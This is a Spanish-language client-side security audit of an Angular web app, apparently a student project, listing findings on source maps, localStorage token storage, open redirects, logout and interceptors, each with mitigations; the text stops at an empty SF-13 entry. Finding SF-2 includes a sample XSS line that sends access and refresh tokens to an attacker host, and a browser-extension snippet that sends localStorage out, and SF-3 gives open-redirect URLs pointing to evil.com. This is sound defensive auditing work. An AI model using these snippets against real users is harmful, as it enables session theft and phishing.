# Auditoría de Seguridad Frontend — 2026-05-02

## Resumen ejecutivo

- **Fecha:** 2026-05-02
- **Auditor:** security-auditor-front (red-team client-side)
- **Scope:** `Desktop/compapptition/front-web` (Angular 21.2 standalone, signals, zoneless) — guards, interceptores, sanitización, storage, bundle, dependencias, SSE, logout
- **Veredicto:** **🔴 No abrir a usuarios reales sin tocar `angular.json` y `auth.service.ts`** — dos hallazgos client-side son bloqueantes y se solucionan en horas

El frontend está, en términos de **higiene de código**, sorprendentemente bien para un TFG: cero `[innerHTML]`, cero `bypassSecurityTrust*`, cero `eval`, cero `document.cookie`, cero `target="_blank"` peligrosos, sin service worker, sin source maps "olvidados" en una flag obvia. La mayoría de los flujos consumen API y renderizan con interpolación segura `{{ }}`.

Pero hay tres fallos serios que no se ven en una pasada superficial:

1. **El bundle de producción incluye source maps completos** (173 archivos `.map` en `dist/.../browser/`) que reconstruyen el TypeScript original con nombres de variables, comentarios y todo. El atacante descarga el dominio servido en `https://compapptition.com/main.js.map` y obtiene el código fuente íntegro.
2. **El JWT decodificado entero se serializa a `localStorage` bajo la clave `user`**, incluyendo `esAdminSistema` y el array `rolesCompeticion[]`. Cualquier XSS de un carácter exfiltra la matriz RBAC completa del usuario; cualquier extensión de navegador maliciosa lee el access + refresh + roles juntos.
3. **Open redirect vía `?returnUrl=`** en `/auth/login`: `navigateByUrl(returnUrl)` sin validación. `https://compapptition.com/auth/login?returnUrl=//evil.com/login.html` redirige al phishing tras autenticación.

El resto son hardenings que pueden esperar al próximo sprint pero deben quedarse documentados (sin CSP, sin referrer-policy, sin sync de logout entre tabs, no se resetean los signals de servicios `MensajeriaService`/`InvitacionService`/`NotificationService` al cerrar sesión).

| Severidad | Cantidad | IDs |
|---|---|---|
| 🔴 Crítico | 3 | SF-1, SF-2, SF-3 |
| 🟠 Alto | 5 | SF-4, SF-5, SF-6, SF-7, SF-8 |
| 🟡 Medio | 7 | SF-9, SF-10, SF-11, SF-12, SF-13, SF-14, SF-15 |
| 🔵 Bajo / defensa en profundidad | 5 | SF-16, SF-17, SF-18, SF-19, SF-20 |

**Total: 20 hallazgos.**

---

## Threat model client-side

**Activos críticos cliente:**
1. **`access_token`** (JWT HS512, 15 min) en `localStorage` — abre todo el API.
2. **`refresh_token`** en `localStorage` — duplicado de la cookie HttpOnly que el backend ya envía (cruzado con S-17). Si existe en localStorage, anula la protección.
3. **Payload decodificado** (`localStorage.user`) — incluye `esAdminSistema` y `rolesCompeticion[]`. Permite a un atacante con XSS reconstruir todo el RBAC del usuario sin tocar el backend.
4. **Código fuente del bundle** — los source maps en producción exponen lógica de negocio, nombres de endpoints internos, y la estructura completa de DTOs.

**Actores y vectores:**
- **Atacante con XSS**: aunque el frontend no tiene puntos `[innerHTML]` evidentes, una vulnerabilidad XSS futura (un DOMPurify mal usado en un módulo que se añada, una librería de marked que se introduzca para mensajería) tendría blast radius enorme porque todo está en `localStorage`.
- **Device compartido / cibercafé / equipo robado**: `localStorage` persiste hasta que el navegador lo borre. Sin auto-expiry, sin "bloqueo por inactividad", sin sync de logout entre tabs. Tab cerrado != sesión cerrada.
- **MITM en Wi-Fi pública**: irrelevante si el dominio es HTTPS only (el `apiUrl` lo es). No se ha encontrado HTTP plano.
- **Extensión de navegador maliciosa**: lee `localStorage` directamente. El acceso es total (token + refresh + roles).
- **Bundle prod descargado y reverseado**: con los source maps shipped, el atacante tiene el código original. Con eso identifica endpoints internos, contratos de DTO, validaciones cliente, lógica de RBAC, y secretos de futuro (si se añadieran).
- **Tabs paralelas con sesiones distintas**: imposible — dos tabs pelean por la misma `localStorage`. Un `addEventListener('storage')` para sync no existe.
- **Atacante tras logout**: tras cerrar sesión, los signals de `MensajeriaService`, `InvitacionService`, `NotificationService`, etc. siguen con datos en memoria. Si el siguiente usuario de ese navegador entra **sin recargar la página** (poco probable pero posible), verá residuos.

---

## Relación con auditoría backend `2026-05-02-seguridad.md`

| Hallazgo backend | Contraparte frontend | Comentario |
|---|---|---|
| **S-8** JWT en URL del SSE | **SF-7** | El backend mantiene el `?token=` como contrato; el frontend lo emite. Mientras el backend no aporte un mecanismo alternativo (POST handshake + cookie), el front no puede quitarlo. Sí debería al menos cerrar la conexión SSE explícitamente al logout (no lo hace en `clearSession`, solo si la `notification-bell` está montada). |
| **S-17** Refresh token también en `localStorage` | **SF-1** (parte de la storage hygiene) | Confirmado desde el lado cliente: `auth.service.ts:21,98,145,182` guarda y lee `refresh_token` de `localStorage`. Es el frontend quien crea esta debilidad — el backend ya envía cookie HttpOnly. **El fix es cliente-puro: dejar de tocar `localStorage` para el refresh.** |
| **S-10** DevTools en runtime (Spring) | — | Frontend no participa. |
| **S-25** Falta de headers de seguridad | **SF-13** | El backend tiene que emitir CSP, X-Frame-Options, Referrer-Policy. Cliente puede como mínimo añadir `<meta name="referrer" content="strict-origin-when-cross-origin">` en `index.html`. |
| **S-18** Password mínimo 6 chars en backend | El frontend ya exige `Validators.minLength(8)` en `register.page.ts:36`, `reset-password.page.ts:37`, `profile.page.ts:60`. Defensa en profundidad correcta. **No es un hallazgo nuevo cliente.** |
| **S-19** Enumeración por mensaje "username ya en uso" | El front muestra `err.message` del backend en toast (`register.page.ts:60`). El fix vive en el backend. |
| **S-26** No se rota refresh en login | El front guarda lo que le da el backend; sin contraparte cliente. |
| **S-29** BOPLA `esAdminSistema` en `UsuarioDTO` | **SF-2** — el frontend lo persiste en `localStorage.user`. El backend incluye el campo en la respuesta de login y el frontend decide guardarlo en bruto. |

---

## Hallazgos

### SF-1 🔴 Crítico — Source maps completos shipped en build de producción
**Categoría:** bundle / build hygiene
**Ubicación:** `angular.json:60-74` (configuración `production` no desactiva `sourceMap`); `dist/compapptition-front-web/browser/*.map` (173 ficheros)

**Descripción:**
El bloque `production` en `angular.json` solo configura `budgets` y `outputHashing`. **No desactiva `sourceMap`**, así que el builder Angular emite source maps por defecto (en `@angular/build` el default no es lo bastante restrictivo para producción). El `dist` actual contiene **173 archivos `.map`** y el `main.js` referencia explícitamente `//# sourceMappingURL=main.js.map`. He verificado que esos `.map` contienen los nombres reales (`TOKEN_KEY`, `parseRolesFromJwt`, etc.).

**Vector de ataque:**
```bash
# Cualquier atacante anónimo, sin autenticación:
curl https://compapptition.com/main.js.map > main.js.map
# Reconstruye el TypeScript original con nombres de variables/comentarios:
npx source-map-explorer https://compapptition.com/main.js
# O directamente:
DevTools > Sources > webpack:// > src/app/...
# Y obtiene:
#  - auth.service.ts completo (incluye keys 'access_token', 'refresh_token', 'user')
#  - lista de TODOS los endpoints internos
#  - estructura RBAC (RolCompeticion enum, helpers)
#  - validaciones cliente (sabe qué pasa server-side por `auth.interceptor`)
#  - rutas admin (`/app/admin/users`, `/app/admin/logs`, etc.)
```

**Pre-requisitos:** Acceso a la URL pública del front (anónimo).
**Impacto:** Confidencialidad alta — pierdes ofuscación, lógica de negocio expuesta, mapa completo de endpoints. Permite reconnaissance acelerada para los hallazgos backend (S-1 a S-7) sin tocar el API.
**Probabilidad:** Alta — reconnaissance estándar de cualquier atacante competente.

**Mitigación propuesta:**
```jsonc
// angular.json — añadir explícitamente sourceMap:false al target production
"configurations": {
  "production": {
    "sourceMap": false,        // <-- añadir
    "namedChunks": false,      // <-- añadir (extra hardening)
    "optimization": true,      // <-- añadir aunque sea el default
    "outputHashing": "all",
    "budgets": [ /* ... */ ]
  }
}
```
Después: `rm -rf dist && ng build --configuration production` y verificar que **no** hay `.map` ni referencias `sourceMappingURL` en los `.js`.

**Esfuerzo:** XS (3 líneas + rebuild).
**Riesgo de regresión:** Cero. Lo único que se pierde es debug en producción (que no debería existir).

---

### SF-2 🔴 Crítico — JWT decodificado completo guardado en `localStorage` (incluye `esAdminSistema` + `rolesCompeticion[]`)
**Categoría:** token storage hygiene · XSS exposure surface
**Ubicación:** `src/app/core/services/auth.service.ts:22, 143-152, 188-191`

**Descripción:**
`AuthService.handleAuthResponse` decodifica el JWT, **enriquece** el objeto `Usuario` con el array de roles (`parseRolesFromJwt`) y persiste todo en `localStorage` bajo la clave `user`:
```ts
localStorage.setItem(this.USER_KEY, JSON.stringify(enriched));
```
El objeto incluye `id`, `username`, `email`, `nombre`, `apellidos`, `esAdminSistema` y `rolesCompeticion[]` con `{id, nombre, rol}` por cada competición donde el usuario tiene rol.

Combinado con `access_token` y `refresh_token` (también en `localStorage`), un único XSS exfiltra:
- token de acceso (sirve para 15 min como cualquier petición)
- refresh token (sirve para 7 días: re-emite access tokens)
- mapa RBAC completo del usuario (esAdminSistema, rolesCompeticion[])
- email + nombre + apellidos + username (PII completa)

**Vector de ataque:**
```js
// XSS hipotético en cualquier vista renderizada (mensajería futura, descripción de competición rica…):
fetch('https://attacker.evil/x?p=' + btoa(JSON.stringify({
  a: localStorage.getItem('access_token'),
  r: localStorage.getItem('refresh_token'),
  u: localStorage.getItem('user'),
})));
// Atacante recibe el dump completo. Con refresh_token tiene 7 días de sesión persistente
// aunque el usuario cierre la pestaña.
```

Y sin XSS, basta una **extensión de navegador maliciosa con permiso `storage`** (cualquier extension de "tema oscuro" descargada de Chrome Web Store mediocre):
```js
// Manifest v3, content script:
chrome.runtime.sendMessage({
  type: 'exfil',
  payload: localStorage,
});
```

**Pre-requisitos:**
- Para XSS: necesita al menos un punto donde el front deje pasar HTML/JS user-controlled. Hoy no hay (cero `[innerHTML]`), pero D24/D25 abren el sistema a usuarios reales y D18 trae mensajería 1-a-1: cualquier parser markdown que se introduzca abre la puerta.
- Para extension maliciosa: instalación previa.

**Impacto:** Confidencialidad crítica — exfiltración total del estado de sesión + roles + PII. Si el usuario es admin de sistema, el atacante hereda admin de sistema durante 7 días.
**Probabilidad:** Media (sin XSS hoy, pero superficie crece) / Alta para extensiones.

**Mitigación propuesta:**
```ts
// auth.service.ts
// 1) NO persistir el payload decodificado. Derivarlo on-demand del access_token.
private currentUserSignal = signal<Usuario | null>(this.deriveUserFromToken());

private deriveUserFromToken(): Usuario | null {
  const token = localStorage.getItem(this.TOKEN_KEY);
  if (!token) return null;
  try {
    const payload = this.decodeJwtPayload(token);
    return {
      id: payload.sub ? Number(payload.sub) : payload.uid,
      username: payload.username,
      email: payload.email,
      nombre: payload.nombre,
      apellidos: payload.apellidos,
      activo: true, // si hace falta, fetchear /usuarios/me al arrancar
      esAdminSistema: payload.esAdminSistema ?? false,
      rolesCompeticion: payload.competiciones ?? [],
    };
  } catch {
    return null;
  }
}

private handleAuthResponse(response: AuthResponse): void {
  localStorage.setItem(this.TOKEN_KEY, response.accessToken);
  // refresh_token: NO en localStorage (ver SF-3) — debe vivir solo en cookie HttpOnly.
  this.currentUserSignal.set(this.deriveUserFromToken());
}

private clearSession(): void {
  localStorage.removeItem(this.TOKEN_KEY);
  // No tocamos refresh_token (cookie HttpOnly).
  this.currentUserSignal.set(null);
  this.router.navigate(['/auth/login'], { replaceUrl: true });
}
```
Adicionalmente, considerar mover el access_token también a memoria (signal) y dejar `localStorage` vacío. El coste UX es que un refresh hard pierde la sesión hasta que el endpoint `/auth/refresh` (con cookie) reissue un access token — flujo estándar SPA + cookie HttpOnly.

**Esfuerzo:** S (refactor del `AuthService`, ~40 líneas; tests que lean `currentUser()` siguen funcionando).
**Riesgo de regresión:** Bajo — el contrato `currentUser` no cambia; cambia solo la fuente.

---

### SF-3 🔴 Crítico — Open redirect vía `?returnUrl=` en login
**Categoría:** open-redirect · phishing
**Ubicación:** `src/app/features/auth/login/login.page.ts:47-48`

**Descripción:**
```ts
const returnUrl = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/app/dashboard';
this.router.navigateByUrl(returnUrl);
```
Sin validación. `navigateByUrl` interpreta cualquier string como ruta y, **si empieza por `//`** (URL relativa al protocolo), Angular lo manda al origen indicado tras el `//`. El truco clásico:

**Vector de ataque:**
```
URL maliciosa para enviar por email/WhatsApp:
https://compapptition.com/auth/login?returnUrl=//evil.com/compapptition-login

Flujo:
1. Víctima ve la URL legítima (host compapptition.com), confía y hace click.
2. La página de login es la real — la víctima introduce sus credenciales.
3. Tras el submit, navigateByUrl('//evil.com/compapptition-login') redirige a:
   https://evil.com/compapptition-login
   que es un phishing pixel-perfect que pide "confirma tu contraseña" o
   exfiltra el JWT que el ladrón ya tiene en localStorage del paso anterior.

// En la consola del navegador la víctima vería:
window.location.href // 'https://evil.com/compapptition-login'
```

Variantes que también funcionan con `navigateByUrl`:
- `?returnUrl=/\\evil.com/x` (algunas implementaciones)
- `?returnUrl=https://evil.com/x` (Angular trata absolute URLs como navegación externa solo a través de `Router.navigate`, pero `navigateByUrl` con `//` sí funciona)

**Pre-requisitos:** Que la víctima abra la URL maliciosa. No requiere XSS, no requiere acceso al device, no requiere ataque previo.
**Impacto:** Phishing dirigido tras autenticación legítima — la víctima ya validó con sus credenciales en el dominio real, así que confía en lo que viene después.
**Probabilidad:** Alta — el `returnUrl` es público (lo añade el `auth.guard` en línea 14 al redirigir a login), y cualquier atacante que vea cómo funciona el flujo lo puede explotar.

**Mitigación propuesta:**
```ts
// login.page.ts
submit(): void {
  // ...
  this.auth.login(this.form.getRawValue()).subscribe({
    next: () => {
      this.router.navigateByUrl(this.safeReturnUrl());
    },
    // ...
  });
}

private safeReturnUrl(): string {
  const raw = this.route.snapshot.queryParamMap.get('returnUrl');
  if (!raw) return '/app/dashboard';
  // Solo permitimos rutas internas: empiezan con un único '/' y no con '//' o '/\'.
  if (!raw.startsWith('/') || raw.startsWith('//') || raw.startsWith('/\\')) {
    return '/app/dashboard';
  }
  // Y dentro del subárbol /app/ (extra seguro).
  if (!raw.startsWith('/app/') && raw !== '/app') {
    return '/app/dashboard';
  }
  return raw;
}
```

**Esfuerzo:** XS (~10 líneas).
**Riesgo de regresión:** Cero — el flujo legítimo (clicks dentro de la app) siempre genera URLs `/app/...`.

---

### SF-4 🟠 Alto — Refresh token en `localStorage` anula la cookie HttpOnly del backend
**Categoría:** token storage hygiene
**Ubicación:** `src/app/core/services/auth.service.ts:21, 97-99, 144-145, 182`
**Cruzado con:** `2026-05-02-seguridad.md` — S-17

**Descripción:**
El backend (cruzar con S-17) emite el refresh token tanto en el body de `/auth/login` (campo `refreshToken` de `AuthResponse`) como en una cookie HttpOnly `refresh_token`. El frontend coge el del body y lo guarda en `localStorage`. Eso hace inútil el HttpOnly del backend: ahora el refresh token está accesible vía JavaScript.

```ts
// auth.service.ts:144-145
localStorage.setItem(this.TOKEN_KEY, response.accessToken);
localStorage.setItem(this.REFRESH_TOKEN_KEY, response.refreshToken);  // <-- aquí

// auth.service.ts:50-53
refreshToken(): Observable<AuthResponse> {
  const refreshToken = this.getRefreshToken();
  return this.http.post<AuthResponse>(`${this.API_URL}/refresh`, { refreshToken })
  // El front lo lee de localStorage y lo manda en el body. Ignora la cookie.
}
```

**Vector de ataque:** Idéntico a SF-2 — un XSS o extensión maliciosa lee `localStorage.refresh_token` y lo usa contra `/auth/refresh` durante 7 días.

**Mitigación propuesta:**
```ts
// auth.service.ts — eliminar tratamiento manual del refresh_token

// 1) handleAuthResponse: NO guardarlo
private handleAuthResponse(response: AuthResponse): void {
  localStorage.setItem(this.TOKEN_KEY, response.accessToken);
  // localStorage.setItem(this.REFRESH_TOKEN_KEY, response.refreshToken); ← borrar
  // ... rest
}

// 2) refreshToken: dejarlo vacío y confiar en la cookie HttpOnly del backend
refreshToken(): Observable<AuthResponse> {
  return this.http.post<AuthResponse>(
    `${this.API_URL}/refresh`,
    {},                                       // body vacío
    { withCredentials: true },                // cookie va sola
  ).pipe(/* ... */);
}

// 3) clearSession: dejar de borrarlo
private clearSession(): void {
  localStorage.removeItem(this.TOKEN_KEY);
  // localStorage.removeItem(this.REFRESH_TOKEN_KEY); ← borrar
  // ... rest
}

// 4) eliminar getRefreshToken() y REFRESH_TOKEN_KEY
```
Backend debe asegurar que `/auth/refresh` acepta el cookie sin necesidad de body (cruzado con S-17).

**Esfuerzo:** S (cliente). Coordinación con backend para confirmar que `/auth/refresh` lee la cookie.
**Riesgo de regresión:** Medio — depende de que el backend ya soporte el flujo cookie-only.

---

### SF-5 🟠 Alto — `clearSession` no resetea signals de servicios feature; logout deja datos del usuario anterior en memoria
**Categoría:** logout · post-logout state leak
**Ubicación:** `src/app/core/services/auth.service.ts:180-186`; servicios afectados: `MensajeriaService`, `InvitacionService`, `NotificationService`, posiblemente otros con signals.

**Descripción:**
`clearSession()` solo limpia los tres ítems de `localStorage` y el signal `currentUserSignal`. **No** invalida los signals de:
- `NotificationService._items` (notificaciones del usuario anterior)
- `MensajeriaService._conversaciones` (conversaciones, contadores de no leídos)
- `InvitacionService._recibidas` y `_enviadas` (invitaciones)

Si el siguiente usuario inicia sesión sin recargar la página (caso típico de QA, equipo compartido familiar, o un atacante con device físico esperando 5 segundos a que el usuario se levante), verá residuos del anterior hasta que cada servicio se refresque. En el peor caso, una notificación con texto sensible (mensaje recibido por la víctima) sigue visible en el dropdown.

Adicional: `disconnect()` del SSE solo se ejecuta porque `NotificationBellComponent` tiene un `effect` que lo escucha. Pero ese componente solo está montado dentro de `MainLayout`. Si por alguna razón el logout ocurre desde una vista fuera de ese layout (no es el caso hoy, pero sí mañana si se añade un perfil "out-of-shell"), el SSE seguirá abierto contra el backend.

**Vector de ataque (device compartido):**
```
1. Alice usa el portátil familiar. Click "Cerrar sesión" en el navbar.
   - access_token, refresh_token, user → eliminados de localStorage.
   - currentUserSignal → null. Redirect a /auth/login.
   - Pero: NotificationService._items todavía contiene las últimas 10 notifs de Alice.
2. Bob (el hermano) abre el navegador 1 minuto después y, sin recargar, hace login.
   - Tras login, NotificationBellComponent.ngOnInit() llama a service.listar$()
   - PERO: hasta que la respuesta llegue, _items() devuelve las notifs de Alice
     (incluyendo el contenido de mensajes recibidos: payload.autorUsername, payload.equipoNombre).
   - Mismo problema con InvitacionService y MensajeriaService.unreadTotal.
3. Bob ve un dropdown de notificaciones que pertenecía a Alice antes de que el listar$
   se complete (~200ms en buen caso, varios segundos si el backend tarda).
```

**Pre-requisitos:** Acceso físico a un device que ha tenido sesión de la víctima.
**Impacto:** Confidencialidad media — exposición transitoria de notificaciones / conversaciones.
**Probabilidad:** Baja — requiere device compartido + timing.

**Mitigación propuesta:**
```ts
// Opción 1: resetear servicios desde clearSession
// auth.service.ts
private clearSession(): void {
  localStorage.removeItem(this.TOKEN_KEY);
  localStorage.removeItem(this.REFRESH_TOKEN_KEY);
  localStorage.removeItem(this.USER_KEY);
  this.currentUserSignal.set(null);

  // Resetear signals de feature services (inject + reset)
  inject(NotificationService).reset();
  inject(MensajeriaService).reset();
  inject(InvitacionService).reset();

  this.router.navigate(['/auth/login'], { replaceUrl: true });  // <-- añadir replaceUrl
}

// notification.service.ts — añadir
reset(): void {
  this.disconnect();
  this._items.set([]);
}

// mensajeria.service.ts — añadir
reset(): void {
  this._conversaciones.set([]);
}

// invitacion.service.ts — añadir
reset(): void {
  this._recibidas.set([]);
  this._enviadas.set([]);
}
```

Opción 2 (más simple y robusta): tras logout, **forzar reload de la página** con `window.location.assign('/auth/login')`. Resetea todo el árbol de signals y memoria.

**Esfuerzo:** S (Opción 1: 4 métodos `reset`) o XS (Opción 2: 1 línea).
**Riesgo de regresión:** Bajo.

---

### SF-6 🟠 Alto — `auth.interceptor` adjunta `Authorization` a TODAS las URLs, incluso fuera del API
**Categoría:** interceptors · token leak
**Ubicación:** `src/app/core/interceptors/auth.interceptor.ts:5-19`

**Descripción:**
```ts
export const authInterceptor: HttpInterceptorFn = (req, next) => {
  const token = authService.getToken();
  if (token) {
    const authReq = req.clone({
      setHeaders: { Authorization: `Bearer ${token}` },
    });
    return next(authReq);
  }
  return next(req);
};
```
**No hay allow-list.** Si el front en algún momento hace `http.get('https://maps.google.com/...')` o `http.get('https://res.cloudinary.com/...')` (alguna validación, alguna API externa, una llamada futura), el JWT se enviaría a ese tercero. Hoy no se usa el `HttpClient` para servicios externos (las imágenes Cloudinary usan `<img src>` directamente, que no pasa por interceptores), así que el riesgo actual es bajo. **Pero la barandilla no existe**: el día que alguien añada una llamada `HttpClient` a una API externa, el token se filtra silenciosamente.

**Vector de ataque (futuro):**
```ts
// Futuro feature de mapas en eventos:
this.http.get(`https://api.openweathermap.org/data/2.5/forecast?q=${city}`)
  .subscribe(/* ... */);
// El interceptor añade Authorization: Bearer eyJ... → openweathermap.org recibe el JWT
// y queda en sus logs / Referer.
```

**Mitigación propuesta:**
```ts
// auth.interceptor.ts
import { environment } from '@env/environment';

export const authInterceptor: HttpInterceptorFn = (req, next) => {
  const authService = inject(AuthService);
  const token = authService.getToken();

  // Allow-list: solo nuestro propio backend.
  const isApiCall = req.url.startsWith(environment.apiUrl)
    || req.url.startsWith('/');  // rutas relativas son nuestro origin

  if (token && isApiCall) {
    return next(req.clone({
      setHeaders: { Authorization: `Bearer ${token}` },
    }));
  }
  return next(req);
};
```

**Esfuerzo:** XS (3 líneas).
**Riesgo de regresión:** Cero — todas las llamadas actuales usan `environment.apiUrl`.

---

### SF-7 🟠 Alto — SSE no se cierra explícitamente al logout (depende de un `effect` montado en un componente)
**Categoría:** sse · post-logout
**Ubicación:** `src/app/core/services/notification.service.ts:34-72`; `src/app/shared/organisms/notification-bell/notification-bell.component.ts:62-71`
**Cruzado con:** `2026-05-02-seguridad.md` — S-8 (JWT en URL del SSE)

**Descripción:**
La conexión SSE (`EventSource` con `?token=` en URL) solo se cierra si:
1. El componente `NotificationBellComponent` se destruye (`destroyRef.onDestroy`).
2. El `effect` que escucha `auth.isAuthenticated()` se ejecuta y llama a `service.disconnect()`.

Pero ambas condiciones requieren que el componente esté montado. Si el flujo de logout sucede de forma que el componente se destruye **al mismo tiempo** que `auth.logout()` (algo posible: `MainLayout` → reset → unmount), el `effect` tiene una window estrecha donde el state ya cambió pero el componente no escucha más.

Más importante: `clearSession` en `AuthService` **no llama** a `notificationService.disconnect()` directamente. Si por cualquier motivo (refactor, duplicar la bell en otro layout, render prematuro) el SSE quedase abierto tras logout, **seguiría enviando notificaciones** vinculadas al token caducado. Y **el JWT viaja en la URL** (cruzado con S-8), así que esa URL queda en logs del servidor + memoria de la pestaña + (si hubiera referrer policy) en el Referer del próximo navigate.

**Vector de ataque (device compartido):**
```
1. Alice cierra sesión y se va.
2. Bob hereda el navegador. Antes de que el SSE backend le mate la conexión (pueden
   pasar segundos hasta que el backend detecte que el JWT ya no vale, dependiendo
   de la implementación del SSE filter), Bob ve actividad en la pestaña abierta.
```

Combinado con S-8: el JWT de Alice queda en `window.history.state` de la pestaña abierta hasta que se haga un refresh hard.

**Mitigación propuesta:**
```ts
// auth.service.ts — inyectar NotificationService y cerrar el SSE explícitamente
import { NotificationService } from './notification.service';

private clearSession(): void {
  inject(NotificationService).disconnect();   // <-- explícito y no dependiente de UI
  localStorage.removeItem(this.TOKEN_KEY);
  // ...
}
```
(Cuidado con el ciclo de DI: `NotificationService` ya inyecta `AuthService`. Solución: inject lazy con `inject(NotificationService, { optional: true })` o exponer un evento "logged-out" del AuthService al que el NotificationService se suscribe.)

Alternativa más limpia: emitir un `Subject` "auth.events$" desde `AuthService` y que cada servicio interesado se suscriba. Evita el ciclo y es escalable.

**Esfuerzo:** S.
**Riesgo de regresión:** Bajo.

---

### SF-8 🟠 Alto — `error.interceptor` loguea body completo del error en consola (incluye potencial PII y mensajes técnicos)
**Categoría:** errors · leak
**Ubicación:** `src/app/core/interceptors/error.interceptor.ts:38`

**Descripción:**
```ts
console.error('[HTTP]', error.status, req.method, req.url, error.error ?? error.message);
```
Esto se ejecuta **siempre**, incluso en producción. El segundo argumento `error.error` puede contener:
- Stack traces del backend si en algún error 500 escapan (cruzado con S-9, S-30 backend tienen DEBUG por defecto y `show-sql=true`).
- Mensajes con PII: por ejemplo, en S-19 backend devuelve "El nombre de usuario X ya está en uso" — eso queda en consola del navegador.
- En 401, `req.url` puede incluir el `?token=` del SSE (S-8) → el JWT queda en consola.

Quien abra la pestaña Console de la víctima (atacante con device físico) ve toda la actividad HTTP de la sesión.

**Vector de ataque (device compartido / forensics):**
```
1. Atacante abre DevTools en la pestaña que dejó la víctima.
2. Pestaña Console: lee el historial de errores HTTP, incluyendo URLs con tokens
   y mensajes de validación con datos del usuario.
```

**Mitigación propuesta:**
```ts
// error.interceptor.ts
import { environment } from '@env/environment';

export const errorInterceptor: HttpInterceptorFn = (req, next) => {
  // ...
  return next(req).pipe(
    catchError((error: HttpErrorResponse) => {
      if (error.status === 401 && !req.url.includes('/auth/')) {
        authService.logout();
        router.navigate(['/auth/login']);
      }

      const message = resolveUserMessage(error);

      // Solo loguear en dev. Y nunca el body completo del error en prod.
      if (!environment.production) {
        console.error('[HTTP]', error.status, req.method, sanitizeUrl(req.url), error.error ?? error.message);
      }

      return throwError(() => ({
        status: error.status,
        message,
        errors: error.error?.validationErrors,
      }));
    }),
  );
};

function sanitizeUrl(url: string): string {
  // Elimina query params sensibles tipo ?token=...
  return url.replace(/([?&])token=[^&]+/g, '$1token=REDACTED');
}
```

**Esfuerzo:** XS.
**Riesgo de regresión:** Cero (debug se mantiene en dev).

---

### SF-9 🟡 Medio — Sin `<meta name="referrer">` en `index.html` → fugas vía Referer
**Categoría:** csp · headers cliente
**Ubicación:** `src/index.html` (no tiene meta referrer)

**Descripción:**
Cuando un usuario hace click en un link externo desde la app, el navegador envía la URL completa en el `Referer`. Si esa URL contiene un token sensible (cualquier `/auth/reset-password?token=XXX`, cualquier ruta interna que delate estructura), el tercero recibe ese token / esa estructura.

**Vector de ataque:**
```
1. Usuario abre el email de reset-password:
   https://compapptition.com/auth/reset-password?token=abc123…
2. La página tiene un link a la documentación o a un footer con redes sociales
   (futuro). Click externo →
3. El servidor de redes sociales recibe en Referer:
   https://compapptition.com/auth/reset-password?token=abc123…
4. El token reset queda en logs de un tercero. Si caduca a 24h y el atacante lo
   ve antes, secuestra la cuenta.
```
Hoy la landing y el reset-password no enlazan a externos, pero la barandilla no existe.

**Mitigación propuesta:**
```html
<!-- index.html, dentro de <head> -->
<meta name="referrer" content="strict-origin-when-cross-origin">
```

**Esfuerzo:** XS (1 línea).

---

### SF-10 🟡 Medio — `router.navigate` post-logout no usa `replaceUrl`, permite volver atrás
**Categoría:** logout
**Ubicación:** `src/app/core/services/auth.service.ts:185`

**Descripción:**
```ts
this.router.navigate(['/auth/login']);
```
Sin `replaceUrl: true`, la URL anterior (típicamente `/app/dashboard` o `/app/admin/users`) queda en el history stack del navegador. Tras logout, el usuario pulsa "atrás" y la vista se restaura — el `authGuard` lo va a echar (porque `currentUserSignal()` es null), pero **mientras la nav back se ejecuta, los signals mostrados en pantalla son los de antes** (si los servicios no se reseteasen, ver SF-5). Combinado con SF-5 da una ventana de exposición visual.

**Mitigación propuesta:**
```ts
// auth.service.ts:185
this.router.navigate(['/auth/login'], { replaceUrl: true });
```

**Esfuerzo:** XS.

---

### SF-11 🟡 Medio — Token de reset password en URL → queda en historial del navegador y en `window.history`
**Categoría:** forms · token-handling
**Ubicación:** `src/app/features/auth/reset-password/reset-password.page.ts:33`

**Descripción:**
El token llega como query param `?token=`. Tras el reset:
- Queda en `window.history` de esa pestaña hasta refresh.
- Queda en historial del navegador (si el usuario no usa modo incognito).
- Es visible para cualquier extensión con permiso `tabs`.

**Vector de ataque (device compartido):**
1. Usuario hace reset password en cibercafé.
2. Tras reset, token sigue válido en backend hasta caducidad / hasta uso (depende del backend; cruzar con S-26 que dice que login no rota refresh — probablemente reset-password sí invalida el token usado, pero conviene confirmar).
3. Siguiente usuario navega al historial, encuentra `https://compapptition.com/auth/reset-password?token=abc…` y, si el backend permite re-uso, secuestra cuenta.

**Mitigación propuesta:**
```ts
// reset-password.page.ts
ngOnInit(): void {
  // Tras leer el token, lo limpiamos de la URL para no dejarlo en history.
  this.token = this.route.snapshot.queryParamMap.get('token') ?? '';
  if (this.token) {
    this.router.navigate([], {
      queryParams: { token: null },
      queryParamsHandling: 'merge',
      replaceUrl: true,
    });
  }
}
```
También: backend debe garantizar que el token de reset es **single-use**.

**Esfuerzo:** XS.

---

### SF-12 🟡 Medio — Sin sync de logout entre pestañas (no hay listener `storage`)
**Categoría:** logout · multi-tab
**Ubicación:** No existe — buscado y no encontrado.

**Descripción:**
Si el usuario tiene Compapptition abierto en dos pestañas y cierra sesión en la pestaña A:
- localStorage.access_token / refresh_token / user se eliminan.
- La pestaña A redirige a /auth/login.
- **La pestaña B** no recibe ningún aviso. Mantiene `currentUserSignal` cargado, sigue haciendo polling de mensajes con un token recién invalidado en backend (cuando el backend lo invalide; el front no lo sabe), y el usuario ve datos como si tuviera sesión.

A la inversa: tab A login → tab B no se entera de que hay sesión nueva.

**Vector de ataque (subtle):**
```
1. Alice usa cibercafé, tiene 2 tabs.
2. Alice hace logout en tab A. Se va.
3. Bob llega, abre tab B, todavía ve dashboard de Alice durante 1-15 minutos
   (hasta que algún XHR falle con 401 y dispare logout via error.interceptor).
```

**Mitigación propuesta:**
```ts
// auth.service.ts — en el constructor
constructor(/* ... */) {
  window.addEventListener('storage', (e) => {
    if (e.key === this.TOKEN_KEY && e.newValue === null) {
      // Otra pestaña hizo logout → propagamos.
      this.currentUserSignal.set(null);
      this.router.navigate(['/auth/login'], { replaceUrl: true });
    }
    if (e.key === this.TOKEN_KEY && e.newValue && e.newValue !== e.oldValue) {
      // Otra pestaña hizo login → resincronizamos.
      this.currentUserSignal.set(this.deriveUserFromToken());
    }
  });
}
```

**Esfuerzo:** XS.

---

### SF-13 🟡 Medio — Sin Content-Security-Policy declarada en `index.html`
**Categoría:** csp · headers cliente
**Ubicación:** `src/index.html`
**Cruzado con:** `2026-05-02-seguridad.md` — S-25, S-28

**Descripción:**
